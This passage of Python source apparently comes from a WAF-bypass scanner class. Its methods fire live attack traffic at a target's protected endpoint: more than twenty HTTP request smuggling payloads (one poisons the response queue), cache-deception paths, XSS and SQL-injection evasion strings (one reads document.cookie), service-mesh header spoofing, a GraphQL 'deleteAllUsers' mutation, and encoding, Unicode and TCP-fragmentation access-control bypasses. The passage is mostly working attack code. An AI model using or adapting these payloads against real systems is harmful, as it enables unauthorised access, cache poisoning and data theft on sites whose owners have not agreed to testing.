                    'subtype': 'Multiple Upgrade Confusion',
                    'description': f'Multiple protocol upgrades → {response.status_code} '
                                   f'(baseline was {upg_baseline})',
                    'protocols': 'websocket, h2c, spdy/3.1',
                    'response_code': response.status_code,
                    'baseline_status': upg_baseline,
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Protocol",
                                   f"Multiple upgrades accepted "
                                   f"({response.status_code} vs baseline {upg_baseline})")
        except:
            pass

    def test_cache_key_confusion(self):
        """
        Comprehensive testing for cache key computation discrepancies, 
        Web Cache Deception, and CPDoS signatures.
        """
        print("  🔑 Testing Cache Key Confusion & Cache Deception...")
        base_host = self.target_url.split('//')[1].split('/')[0]

        # 1. Advanced Case & Extension Variations (Web Cache Deception / CPDoS)
        case_variations = [
            ('/ADMIN', base_host),
            ('/admin', base_host.upper()),
            ('/Admin', base_host.capitalize()),
            ('/admin/', base_host),
            ('/admin/.', base_host),
            ('/admin/..;/', base_host), # Path normalization confusion
            ('/admin.js', base_host),   # Static extension spoofing
            ('/admin.JS', base_host),   # Case variation on extension
            ('/admin.css', base_host),
            ('/admin%2f', base_host),   # Encoded slash
            ('/admin%00', base_host),   # Null byte injection
            ('/admin?%0d%0a', base_host) # CRLF in query
        ]

        responses = {}
        for path, host in case_variations:
            try:
                # Test both with and without the variation to check for cache hits/misses
                full_url = f"{self.target_url}{path}" if path.startswith('/') else f"{self.target_url}/{path}"
                response = self.session.get(
                    full_url,
                    headers={'Host': host},
                    timeout=5,
                    allow_redirects=False
                )
                key = f"{path} (Host: {host})"
                responses[key] = response.status_code
                
                # Check for Web Cache Deception (200 OK on sensitive path with static extension)
                if '.js' in path.lower() or '.css' in path.lower():
                    if response.status_code == 200:
                         self.log_discovery("WARNING", "Cache", f"Potential Web Cache Deception on {path}")
            except:
                pass

        # Issue #83: >1 unique status among case variations is NOT enough
        # to call this a cache-key discrepancy — normal servers return
        # 200/301/404 for /admin vs /ADMIN vs /admin.js by design. Require
        # that the SAME logical path returns DIFFERENT statuses for the
        # SAME host-case — that's a real cache-key quirk, not routing.
        # Group by normalized (lowercased path, lowercased host) → the
        # original tuples that share the normalized form should behave
        # identically. If they diverge, it's a real cache-key discrepancy.
        from collections import defaultdict
        groups: dict = defaultdict(set)
        # responses is dict with keys formatted "path (Host: host)"
        for key, status in responses.items():
            # key format "/ADMIN (Host: example.com)" — normalize both parts
            try:
                path_part, host_part = key.split(' (Host: ', 1)
                host_part = host_part.rstrip(')')
            except ValueError:
                continue
            norm = (path_part.lower(), host_part.lower())
            groups[norm].add(status)
        true_discrepancies = {n: sts for n, sts in groups.items() if len(sts) > 1}
        if true_discrepancies:
            discrepancy = {
                'type': 'Cache Key Confusion',
                'subtype': 'Case/Extension Sensitivity',
                'description': (f'Cache treats {len(true_discrepancies)} path/host '
                                f'variation(s) inconsistently (same logical '
                                f'target → different statuses)'),
                'responses': responses,
                'divergent_groups': {str(k): sorted(v) for k, v in true_discrepancies.items()},
            }
            self.chain_map['discrepancies'].append(discrepancy)
            self.log_discovery("Discrepancy", "Cache",
                               f"Found {len(true_discrepancies)} logical "
                               f"path(s) with divergent cache behaviour")

        # 2. Advanced Parameter & Separator Confusion (Cache Poisoning)
        param_variations = [
            '/?b=2&a=1',            # Order confusion
            '/?a=1&b=2',            # Standard
            '/?a=1&b=2&',           # Trailing separator
            '/?a=1;b=2',            # Semicolon separator (Akamai/others)
            '/?a=1&a=2',            # Parameter pollution (duplicate)
            '/?a=1#fragment',       # Fragment in key?
            '/?__proto__=1',        # Prototype pollution check
            '/?id=1\0',             # Null byte in query
            '/?cb=' + str(int(time.time())), # Cache buster test
            '/?a[]=1&a[]=2',        # Array notation
            '/??a=1',               # Double question mark
            '/?a=1&&b=2',           # Empty parameter
            '/?%20a=1',             # Encoded space in key
            '/?a=%201'              # Encoded space in value
        ]

        param_responses = {}
        for params in param_variations:
            try:
                # Detect if the cache ignores certain parameters
                response = self.session.get(f"{self.target_url}{params}", timeout=5, allow_redirects=False)
                param_responses[params] = response.status_code
            except:
                pass

        if len(set(param_responses.values())) > 1:
            discrepancy = {
                'type': 'Cache Key Confusion',
                'subtype': 'Parameter/Separator Confusion',
                'description': 'Query parameter handling affects cache behavior',
                'variations': param_responses
            }
            self.chain_map['discrepancies'].append(discrepancy)
            self.log_discovery("Discrepancy", "Cache", "Parameter/Separator handling is inconsistent")

    def test_parser_backtracking_dos(self):
        """Test parser algorithmic complexity"""
        print("  ⏱️ Testing Parser Backtracking...")

        # Nested Parameter Parsing Complexity
        try:
            nested_params = []
            for i in range(5):
                for j in range(5):
                    for k in range(5):
                        nested_params.append(f'p[{i}][{j}][{k}]=v')

            complex_query = '&'.join(nested_params)

            start_time = time.time()
            self.session.get(
                f"{self.forbidden_endpoint}/?{complex_query}",
                timeout=10
            )
            elapsed = time.time() - start_time

            if elapsed > 2:
                discrepancy = {
                    'type': 'Parser Complexity',
                    'subtype': 'Nested Parameter DoS',
                    'description': 'Nested parameters cause slow parsing',
                    'processing_time': elapsed,
                    'complexity': 'O(n³)',
                    'param_count': len(nested_params)
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Parser DoS", f"Slow parsing: {elapsed:.2f}s")
        except:
            pass

    def test_integer_overflow_length(self):
        """Test integer overflow in length calculations"""
        print("  🔢 Testing Integer Overflow in Lengths...")

        overflow_values = [
            ('2^32', '4294967296'),
            ('2^31', '2147483648'),
            ('Negative', '-1'),
            ('Scientific', '1e3'),
            ('Hex', '0x100')
        ]

        for name, value in overflow_values:
            try:
                headers = {
                    'Content-Length': value,
                    'Transfer-Encoding': 'chunked'
                }

                response = self.session.post(
                    self.forbidden_endpoint,
                    headers=headers,
                    data=b'test',
                    timeout=5
                )

                if response.status_code not in [400, 411, 413]:
                    discrepancy = {
                        'type': 'Integer Overflow',
                        'subtype': f'{name} Content-Length',
                        'description': f'Non-standard length value accepted: {value}',
                        'length_value': value,
                        'response_code': response.status_code
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "Integer", f"{name} length: {value}")
            except:
                pass

    def test_toctou_race_conditions(self):
        """Test Time-of-Check vs Time-of-Use race conditions"""
        print("  ⚡ Testing TOCTOU Race Conditions...")

        if not self.discovered_forbidden_endpoint and not self.skip_forbidden_tests:
            print("    ⚠️ Skipping TOCTOU test - no forbidden endpoint available")
            return

        try:
            results = []
            test_endpoint = self.forbidden_endpoint or f"{self.target_url}/api/admin"

            def race_request(delay):
                time.sleep(delay)
                try:
                    resp = self.session.get(test_endpoint, timeout=3)
                    results.append((delay, resp.status_code))
                except:
                    results.append((delay, 'error'))

            threads = []
            for delay in [0, 0.001, 0.01, 0.05]:
                thread = threading.Thread(target=race_request, args=(delay,))
                threads.append(thread)
                thread.start()

            for thread in threads:
                thread.join()

            status_codes = [r[1] for r in results if r[1] != 'error']
            if len(set(status_codes)) > 1:
                discrepancy = {
                    'type': 'TOCTOU Race',
                    'subtype': 'Async Validation',
                    'description': 'Race condition in request validation',
                    'timing_results': results,
                    'unique_responses': len(set(status_codes))
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "TOCTOU", f"Race condition detected: {len(set(status_codes))} responses")
        except:
            pass

    def test_quic_http3_confusion(self):
        """Test QUIC/HTTP3 specific discrepancies"""
        print("  🚀 Testing QUIC/HTTP3 Confusion...")

        if self.protocols['http3']:
            try:
                headers = {
                    'Alt-Used': 'evil.com:443',
                    'Alt-Svc': 'h3-29=":443"; ma=86400'
                }

                response = self.session.get(self.forbidden_endpoint, headers=headers, timeout=5)

                if response.status_code == 200:
                    discrepancy = {
                        'type': 'QUIC/HTTP3',
                        'subtype': 'Alt-Svc Manipulation',
                        'description': 'Alt-Svc headers accepted and may affect routing',
                        'headers': headers
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "QUIC", "Alt-Svc manipulation possible")
            except:
                pass

    def test_ml_waf_evasion(self):
        """
        Advanced testing for ML-based WAF evasion using adversarial attacks, 
        token distribution manipulation, and context window overflows.
        """
        print("  🤖 Testing ML WAF Evasion (Adversarial Attacks)...")
        
        evasion_scenarios = [
            # 1. Adversarial Padding (Noise Injection)
            {
                'name': 'Benign Token Padding',
                'description': 'Injecting high-frequency benign tokens to lower malicious score',
                'payload': lambda: f"{' '.join(random.choices(['user', 'profile', 'settings', 'view', 'item'], k=150))} <script>alert(1)</script> {' '.join(random.choices(['about', 'contact', 'help', 'search', 'home'], k=150))}",
                'method': 'GET'
            },
            
            # 2. Semantic Jittering (Comment/Whitespace Injection)
            {
                'name': 'Semantic Jittering',
                'description': 'Using non-functional syntax changes to break pattern recognition',
                'payload': lambda: "SEL/**/ECT pas/**/swd FR/**/OM us/**/ers WH/**/ERE '1'='1'",
                'method': 'GET'
            },
            
            # 3. Unicode Homoglyph Attack
            {
                'name': 'Unicode Homoglyph',
                'description': 'Using look-alike unicode characters to bypass string matching',
                'payload': lambda: "<scr\u0456pt>al\u0435rt(1)</scr\u0456pt>", # Uses Cyrillic 'і' and 'е'
                'method': 'GET'
            },
            
            # 4. Context Window Overflow (Post Body)
            {
                'name': 'Context Window Overflow',
                'description': 'Exceeding the input window size of the ML model',
                'payload': lambda: ("A" * 8192) + " <img src=x onerror=alert(1)> " + ("B" * 8192),
                'method': 'POST'
            },
            
            # 5. Token Squashing (Concatenation)
            {
                'name': 'Token Squashing',
                'description': 'Avoiding spaces between tokens to break tokenization',
                'payload': lambda: "window['al'+'ert'](document['coo'+'kie'])",
                'method': 'GET'
            },
            
            # 6. Base64/Nested Encoding Confusion
            {
                'name': 'Double Encoding Confusion',
                'description': 'Forcing recursive decoding which might be limited in ML models',
                'payload': lambda: urllib.parse.quote(urllib.parse.quote("<script>alert(1)</script>")),
                'method': 'GET'
            },
            
            # 7. Distribution Shift (Character Frequency)
            {
                'name': 'Character Frequency Shift',
                'description': 'Using rare but valid encodings to shift character distribution',
                'payload': lambda: "".join([f"&#x{ord(c):02x};" for c in "<script>alert(1)</script>"]),
                'method': 'GET'
            }
        ]

        for scenario in evasion_scenarios:
            try:
                payload = scenario['payload']()
                if scenario['method'] == 'GET':
                    response = self.session.get(
                        f"{self.forbidden_endpoint}/?q={payload}",
                        timeout=5,
                        allow_redirects=False
                    )
                else:
                    response = self.session.post(
                        self.target_url,
                        data={'input': payload},
                        timeout=5,
                        allow_redirects=False
                    )

                # If the WAF doesn't block (usually 403/406), it might be an evasion
                if response.status_code not in [403, 406]:
                    self.discrepancies.append({
                        'type': 'ML WAF Evasion',
                        'subtype': scenario['name'],
                        'description': scenario['description'],
                        'payload': payload[:100] + '...',
                        'response_code': response.status_code,
                        'severity': 'HIGH'
                    })
                    print(f"    [!] Potential ML Evasion: {scenario['name']} ({response.status_code})")
            except Exception:
                # print(f"    [x] Scenario failed: {scenario['name']} ({str(e)})")
                pass

    def test_container_orchestration_bypass(self):
        """Test container/orchestration layer bypasses"""
        print("  🐳 Testing Container Orchestration Bypass...")

        try:
            test_endpoint = self.forbidden_endpoint or f"{self.target_url}/admin"

            k8s_headers = {
                'X-Forwarded-Host': 'admin-service.default.svc.cluster.local',
                'X-Envoy-Decorator-Operation': 'admin-service.admin.svc.cluster.local/*',
                'X-B3-TraceId': ''.join(random.choices('0123456789abcdef', k=32)),
                'X-B3-SpanId': ''.join(random.choices('0123456789abcdef', k=16))
            }

            response = self.session.get(
                test_endpoint,
                headers=k8s_headers,
                timeout=5
            )

            if response.status_code == 200:
                discrepancy = {
                    'type': 'Container Orchestration',
                    'subtype': 'Service Mesh Headers',
                    'description': 'K8s service mesh headers affect routing',
                    'headers': k8s_headers,
                    'response_code': response.status_code
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "K8s", "Service mesh header bypass")
        except:
            pass

    def test_graphql_rest_confusion(self):
        """Test GraphQL-REST gateway confusion"""
        print("  📊 Testing GraphQL-REST Gateway Confusion...")

        try:
            graphql_in_rest = {
                'path': '/api/users/1;query{admin{password}}',
                'headers': {'Content-Type': 'application/json'}
            }

            response = self.session.get(
                f"{self.forbidden_endpoint}{graphql_in_rest['path']}",
                headers=graphql_in_rest['headers'],
                timeout=5
            )

            if 'admin' in response.text or 'graphql' in response.text.lower():
                discrepancy = {
                    'type': 'GraphQL-REST Confusion',
                    'subtype': 'REST to GraphQL Injection',
                    'description': 'GraphQL query in REST endpoint',
                    'injection_point': 'URL path parameter',
                    'response_code': response.status_code
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "GraphQL", "REST-GraphQL boundary confusion")
        except:
            pass

        # GraphQL Batching via REST
        try:
            batch_payload = {
                'query': [
                    'query { user { name } }',
                    'mutation { deleteAllUsers }'
                ]
            }

            response = self.session.post(
                f"{self.target_url}/graphql",
                json=batch_payload,
                timeout=5
            )

            if response.status_code == 200:
                discrepancy = {
                    'type': 'GraphQL-REST Confusion',
                    'subtype': 'Batch Query Injection',
                    'description': 'GraphQL batching accepted via REST',
                    'technique': 'Array of queries'
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "GraphQL", "Batch queries accepted")
        except:
            pass

    def test_http_smuggling(self):
        """Test for HTTP request smuggling vulnerabilities"""
        print("  🔀 Testing HTTP Request Smuggling...")

        smuggling_payloads = [
            {
                'headers': {
                    'Content-Length': '13',
                    'Transfer-Encoding': 'chunked'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked',
                    'Content-Length': '0'
                },
                'data': '1\r\nZ\r\n0\r\n\r\n'
            },
            {
                'headers': {
                    'Content-Length': '6',
                    'Transfer-Encoding': 'chunked'
                },
                'data': '0\r\n\r\nX'
            },
            {
                'headers': {
                    'Content-Length': '44',
                    'Transfer-Encoding': 'chunked'
                },
                'data': (
                    '0\r\n\r\n'
                    'GET /admin HTTP/1.1\r\n'
                    'Host: internal\r\n\r\n'
                )
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked',
                    'Content-Length': '4'
                },
                'data': '5\r\nHELLO\r\n0\r\n\r\n'
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked',
                    'Content-Length': '1'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': [
                    ('Transfer-Encoding', 'identity'),
                    ('Transfer-Encoding', 'chunked')
                ],
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': [
                    ('Content-Length', '6'),
                    ('Content-Length', '44')
                ],
                'data': 'GET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': [
                    ('Content-Length', '44'),
                    ('Content-Length', '6')
                ],
                'data': 'GET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': [
                    ('Transfer-Encoding', 'chunked '),
                    ('Transfer-Encoding', 'Chunked'),
                    ('Transfer-Encoding', 'chunked\t'),
                    ('Transfer-Encoding', 'chunked, identity'),
                    ('Transfer-Encoding', 'identity, chunked'),
                    ('Content-Length', '4')
                ],
                'data': '0\r\n\r\n'
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked'
                },
                'data': '0\n\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked'
                },
                'data': 'FFFFFFFF\r\n0\r\n\r\n'
            },
            {
                'headers': {
                    'Transfer-Encoding': 'chunked',
                    'Content-Length': '0'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # TE.TE with unknown obfuscated value (PortSwigger academy):
            # one parser ignores "Transfer-encoding: cow", the other honors
            # the real "Transfer-Encoding: chunked" → desync.
            {
                'headers': [
                    ('Transfer-Encoding', 'chunked'),
                    ('Transfer-encoding', 'cow'),
                    ('Content-Length', '4')
                ],
                'data': (
                    '5c\r\n'
                    'GPOST / HTTP/1.1\r\n'
                    'Content-Length: 15\r\n\r\n'
                    'x=1\r\n'
                    '0\r\n\r\n'
                )
            },
            # Header-name obfuscation: space before colon
            {
                'headers': [
                    ('Transfer-Encoding ', 'chunked'),
                    ('Content-Length', '6')
                ],
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # Header-name obfuscation: tab in name
            {
                'headers': [
                    ('Transfer-Encoding\t', 'chunked'),
                    ('Content-Length', '6')
                ],
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # TE value pollution: q-param syntax
            {
                'headers': {
                    'Transfer-Encoding': 'chunked;q=1',
                    'Content-Length': '6'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # TE value pollution: trailing CRLF in value (double \r\n)
            {
                'headers': {
                    'Transfer-Encoding': 'chunked\r\n',
                    'Content-Length': '6'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # Header oversizing: front-end accepts large header, back-end may
            # truncate and miss the trailing TE → CL interpretation diverges.
            {
                'headers': {
                    'X-Padding': 'A' * 8192,
                    'Content-Length': '44',
                    'Transfer-Encoding': 'chunked'
                },
                'data': '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
            },
            # Response Queue Poisoning: smuggled body is a crafted HTTP/1.1
            # response. Backends that feed it into the response queue
            # answer the next victim with the attacker's body.
            {
                'headers': {
                    'Content-Length': '4',
                    'Transfer-Encoding': 'chunked'
                },
                'data': (
                    '0\r\n\r\n'
                    'HTTP/1.1 200 OK\r\n'
                    'Content-Type: text/html\r\n'
                    'Content-Length: 30\r\n\r\n'
                    '<html>poisoned-internal</html>'
                )
            },
            # WebSocket upgrade smuggling: trailing request forces a WS
            # handshake on the smuggled stream.
            {
                'headers': {
                    'Content-Length': '4',
                    'Transfer-Encoding': 'chunked'
                },
                'data': (
                    '0\r\n\r\n'
                    'GET /chat HTTP/1.1\r\n'
                    'Host: internal\r\n'
                    'Upgrade: websocket\r\n'
                    'Connection: Upgrade\r\n'
                    'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n'
                    'Sec-WebSocket-Version: 13\r\n\r\n'
                )
            }
        ]

        for i, payload in enumerate(smuggling_payloads):
            try:
                marker = self.generate_unique_markers()['uuid']
                data_with_marker = payload['data'].replace('internal', marker)

                # Check if headers is a list (duplicate headers) or dict (normal headers)
                if isinstance(payload['headers'], list):
                    response = self.send_request_with_duplicate_headers(
                        'POST',
                        self.forbidden_endpoint,
                        payload['headers'],
                        data=data_with_marker,
                        timeout=5
                    )
                else:
                    response = self.session.post(
                        self.forbidden_endpoint,
                        headers=payload['headers'],
                        data=data_with_marker,
                        timeout=5
                    )

                marker_echoed = marker in response.text
                # 400/413/414 = server correctly rejected malformed request → not a vulnerability.
                # Record only when: marker echoed back, or server gave unexpected 2xx/5xx.
                unexpected_status = response.status_code in [200, 201, 202, 500, 502, 503]
                if marker_echoed or unexpected_status:
                    discrepancy = {
                        'type': 'HTTP Smuggling',
                        'test_id': f'smuggling_{i}',
                        'payload': payload,
                        'response_code': response.status_code,
                        'evidence': marker_echoed,
                        'severity': 'CRITICAL' if marker_echoed else 'MEDIUM',
                        'is_confirmed_bypass': marker_echoed,
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "HTTP Smuggling", f"Potential smuggling in test {i}")
            except:
                continue

    def test_unicode_confusion(self):
        """Test Unicode normalization discrepancies"""
        print("  🧬 Testing Unicode Confusion...")

        unicode_tests = [
            {
                'original': '/admin',
                'nfc': '/admin',
                'nfd': '/\u0061\u0300\u0064\u006D\u0069\u006E',
                'confusables': '/αdmin',
            },
            {
                'original': '/admin',
                'zwsp': '/ad\u200Bmin',
                'zwnj': '/ad\u200Cmin',
                'zwj': '/ad\u200Dmin',
            }
        ]

        for test_group in unicode_tests:
            original = test_group['original']

            for variant_name, variant_path in test_group.items():
                if variant_name == 'original':
                    continue

                try:
                    resp_original = self.session.get(f"{self.forbidden_endpoint}{original}")
                    resp_variant = self.session.get(f"{self.forbidden_endpoint}{variant_path}")

                    if resp_original.status_code != resp_variant.status_code:
                        discrepancy = {
                            'type': 'Unicode Confusion',
                            'variant': variant_name,
                            'original_path': original,
                            'variant_path': variant_path,
                            'original_code': resp_original.status_code,
                            'variant_code': resp_variant.status_code
                        }
                        self.chain_map['discrepancies'].append(discrepancy)
                        self.log_discovery("Discrepancy", "Unicode", f"{variant_name}: {resp_original.status_code} vs {resp_variant.status_code}")
                except:
                    continue

    def test_encoding_discrepancies(self):
        """Test multi-layer encoding discrepancies"""
        print("  🔢 Testing Encoding Discrepancies...")

        test_path = "/admin"
        encoding_chains = [
            {
                'name': 'Double URL Encoding',
                'path': urllib.parse.quote(urllib.parse.quote(test_path)),
            },
            {
                'name': 'HTML Entity Encoding',
                'path': ''.join(f'&#{ord(c)};' for c in test_path),
            },
            {
                'name': 'Mixed Encoding',
                'path': test_path.replace('a', '%61').replace('d', '&#100;'),
            },
            {
                'name': 'Base64 Parameter',
                'path': f"/?path={base64.b64encode(test_path.encode()).decode()}",
            }
        ]

        try:
            baseline = self.session.get(f"{self.forbidden_endpoint}{test_path}")
        except:
            return

        for encoding in encoding_chains:
            try:
                response = self.session.get(f"{self.forbidden_endpoint}{encoding['path']}")

                if (baseline.status_code in [401, 403]
                        and response.status_code in [200, 201, 202, 204]):
                    discrepancy = {
                        'type': 'Encoding Discrepancy',
                        'encoding_name': encoding['name'],
                        'encoded_path': encoding['path'],
                        'baseline_code': baseline.status_code,
                        'encoded_code': response.status_code,
                        'severity': 'HIGH',
                        'is_confirmed_bypass': True,
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "Encoding", f"{encoding['name']}: {baseline.status_code} vs {response.status_code}")
            except:
                continue

    def test_parameter_pollution(self):
        """Test parameter pollution discrepancies"""
        print("  🔀 Testing Parameter Pollution...")

        pollution_tests = [
            "?param=value1&param=value2",
            "?param=value1&PARAM=value2",
            "?param[]=value1&param[]=value2",
            "?param=value1&param%5b%5d=value2"
        ]

        responses = {}
        for test in pollution_tests:
            try:
                response = self.session.get(f"{self.forbidden_endpoint}{test}")
                responses[test] = response.status_code
            except:
                responses[test] = f"Error"

        unique_responses = set(responses.values())
        if len(unique_responses) > 1:
            discrepancy = {
                'type': 'Parameter Pollution',
                'pollution_responses': responses,
                'unique_responses': len(unique_responses)
            }
            self.chain_map['discrepancies'].append(discrepancy)
            self.log_discovery("Discrepancy", "Parameter Pollution", f"Inconsistent parameter handling: {len(unique_responses)} different responses")

    def test_tcp_fragmentation(self):
        """Test TCP fragmentation bypass techniques"""
        print("  🌊 Testing TCP Fragmentation Bypass...")

        try:
            import socket

            target_host = self.parsed_url.hostname
            target_port = 443 if self.parsed_url.scheme == 'https' else 80

            request_part1 = b"GET /adm"
            request_part2 = b"in HTTP/1.1\r\nHost: " + target_host.encode() + b"\r\n\r\n"

            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            if self.parsed_url.scheme == 'https':
                import ssl
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                context.minimum_version = ssl.TLSVersion.TLSv1_2
                sock = context.wrap_socket(sock, server_hostname=target_host)

            sock.connect((target_host, target_port))
            sock.send(request_part1)
            time.sleep(0.01)
            sock.send(request_part2)

            response = sock.recv(4096).decode('utf-8', errors='ignore')
            sock.close()

            if "200 OK" in response or "admin" in response.lower():
                discrepancy = {
                    'type': 'TCP Fragmentation',
                    'description': 'TCP fragmentation may bypass WAF inspection',
                    'evidence': 'Fragmented request processed differently',
                    'payload': {'part1': request_part1.decode('utf-8', errors='ignore'), 'part2': request_part2.decode('utf-8', errors='ignore')}
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "TCP Fragmentation", "Potential fragmentation bypass")
        except:
            pass

    def test_compression_bomb(self):
        """Test compression bomb bypass technique"""
        print("  💣 Testing Compression Bomb Bypass...")

        try:
            large_payload = "A" * 10000
            compressed_payload = gzip.compress(large_payload.encode())

            headers = {
                'Content-Encoding': 'gzip',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Content-Length': str(len(compressed_payload))
            }

            response = self.session.post(
                self.forbidden_endpoint,
                data=compressed_payload,
                headers=headers,
                timeout=10
            )

            if response.status_code in [200, 413, 414, 502]:
                discrepancy = {
                    'type': 'Compression Bypass',
                    'description': 'Compression may affect WAF inspection',
                    'compressed_size': len(compressed_payload),
                    'uncompressed_size': len(large_payload),
                    'ratio': len(large_payload) / len(compressed_payload),
                    'response_code': response.status_code
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Compression", f"Compression ratio: {discrepancy['ratio']:.1f}x")
        except:
            pass

    def test_timing_race_conditions(self):
        """Test timing-based parser race conditions"""
        print("  ⏱️  Testing Timing Race Conditions...")

        try:
            import threading
            import queue

            results = queue.Queue()

            def send_delayed_request(delay, request_data):
                time.sleep(delay)
                try:
                    response = self.session.post(self.forbidden_endpoint, data=request_data, timeout=5)
                    results.put(('success', response.status_code, delay))
                except Exception as e:
                    results.put(('error', str(e), delay))

            test_data = "param=value&admin=true"
            delays = [0, 0.001, 0.01, 0.1]

            threads = []
            for delay in delays:
                thread = threading.Thread(target=send_delayed_request, args=(delay, test_data))
                threads.append(thread)
                thread.start()

            for thread in threads:
                thread.join()

            timing_results = []
            while not results.empty():
                timing_results.append(results.get())

            status_codes = [r[1] for r in timing_results if r[0] == 'success']
            if len(set(status_codes)) > 1:
                discrepancy = {
                    'type': 'Timing Race Condition',
                    'description': 'Timing affects request processing',
                    'timing_results': timing_results,
                    'unique_responses': len(set(status_codes))
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Timing Race", f"Timing-dependent responses: {len(set(status_codes))}")
        except:
            pass

    def test_anchor_tag_mutations(self):
        """
        Test WAF bypass using <a> tag mutation points.

        Sends mutated <a href> payloads to the forbidden endpoint as POST body
        parameters and query parameters. WAFs that pattern-match on fixed strings
        like '<a href="javascript:' may miss mutations at specific points inside
        the tag. A 200 response is a confirmed bypass; other status changes are
        discrepancies worth investigating.
        """
        print("  🔗 Testing Anchor Tag Mutation Points...")

        if not ADVANCED_MODULES_AVAILABLE:
            print("    ⚠ AnchorTagMutationEngine not available (advanced modules missing)")
            return

        try:
            engine = AnchorTagMutationEngine()
        except Exception as e:
            print(f"    ⚠ Could not initialise AnchorTagMutationEngine: {e}")
            return

        mutations = engine.generate_all()
        confirmed = 0
        discrepancies = 0

        for mutation in mutations:
            payload = mutation['payload']
            mp = mutation['mutation_point']
            desc = mutation['description']

            # Test as POST body parameter
            try:
                response = self.session.post(
                    self.forbidden_endpoint,
                    data={'input': payload, 'q': payload},
                    headers={'Content-Type': 'application/x-www-form-urlencoded'},
                    timeout=5,
                    allow_redirects=False
                )
                status = response.status_code
                if status not in [400, 401, 403, 404, 429]:
                    is_confirmed_bypass = status in [200, 201, 202, 203, 204, 205, 206]
                    if status in [200, 201]:
                        sev = 'CRITICAL'
                    elif status in [202, 203, 204, 205, 206]:
                        sev = 'HIGH'
                    else:
                        sev = 'LOW'
                    if sev == 'LOW' and not is_confirmed_bypass:
                        pass
                    else:
                        self.discrepancies.append({
                            'type': 'Anchor Tag Mutation',
                            'mutation_point': mp,
                            'description': desc,
                            'payload': payload,
                            'method': 'POST',
                            'forbidden_url': self.forbidden_endpoint,
                            'response_code': status,
                            'severity': sev,
                            'is_confirmed_bypass': is_confirmed_bypass,
                            'evidence': f'POST body: status changed 403 → {status}',
                        })
                    if is_confirmed_bypass:
                        confirmed += 1
                        print(f"    ~ Discrepancy Confirmed [{mp}] {desc} → {status}")
                    else:
                        discrepancies += 1
            except Exception:
                pass

            # Test as GET query parameter
            try:
                import urllib.parse as _up
                test_url = self.forbidden_endpoint + '?q=' + _up.quote(payload, safe='')
                response = self.session.get(
                    test_url,
                    timeout=5,
                    allow_redirects=False
                )
                status = response.status_code
                if status not in [400, 401, 403, 404, 429]:
                    is_confirmed_bypass = status in [200, 201, 202, 203, 204, 205, 206]
                    if status in [200, 201]:
                        sev = 'CRITICAL'
                    elif status in [202, 203, 204, 205, 206]:
                        sev = 'HIGH'
                    else:
                        sev = 'LOW'
                    if sev != 'LOW' or is_confirmed_bypass:
                        self.discrepancies.append({
                            'type': 'Anchor Tag Mutation',
                            'mutation_point': mp,
                            'description': desc,
                            'payload': payload,
                            'method': 'GET',
                            'forbidden_url': test_url,
                            'response_code': status,
                            'severity': sev,
                            'is_confirmed_bypass': is_confirmed_bypass,
                            'evidence': f'GET param: status changed 403 → {status}',
                        })
                    if is_confirmed_bypass:
                        confirmed += 1
                        print(f"    ~ Discrepancy Confirmed [{mp}] {desc} (GET) → {status}")
                    else:
                        discrepancies += 1
            except Exception:
                pass

        print(f"    📊 Anchor Tag Mutations: {confirmed} confirmed discrepancies, "
              f"{discrepancies} discrepancies out of {len(mutations)} mutations tested")

    # ========================================================================
    # ADVANCED BYPASS DISCOVERY METHODS (v4.0 - Revolutionary Techniques)
    # ========================================================================

    def test_advanced_response_differential(self):
        """
        🧠 ADVANCED: Statistical response differential analysis using Bayesian inference.

        Revolutionary technique combining:
        - Z-score anomaly detection
        - Shannon entropy analysis
        - Mahalanobis distance in feature space
        - Bayesian probability assessment
        """
        if not self.advanced_enabled or not self.differential_analyzer:
            return

        print("\n  🔬 Testing Advanced Response Differential Analysis...")
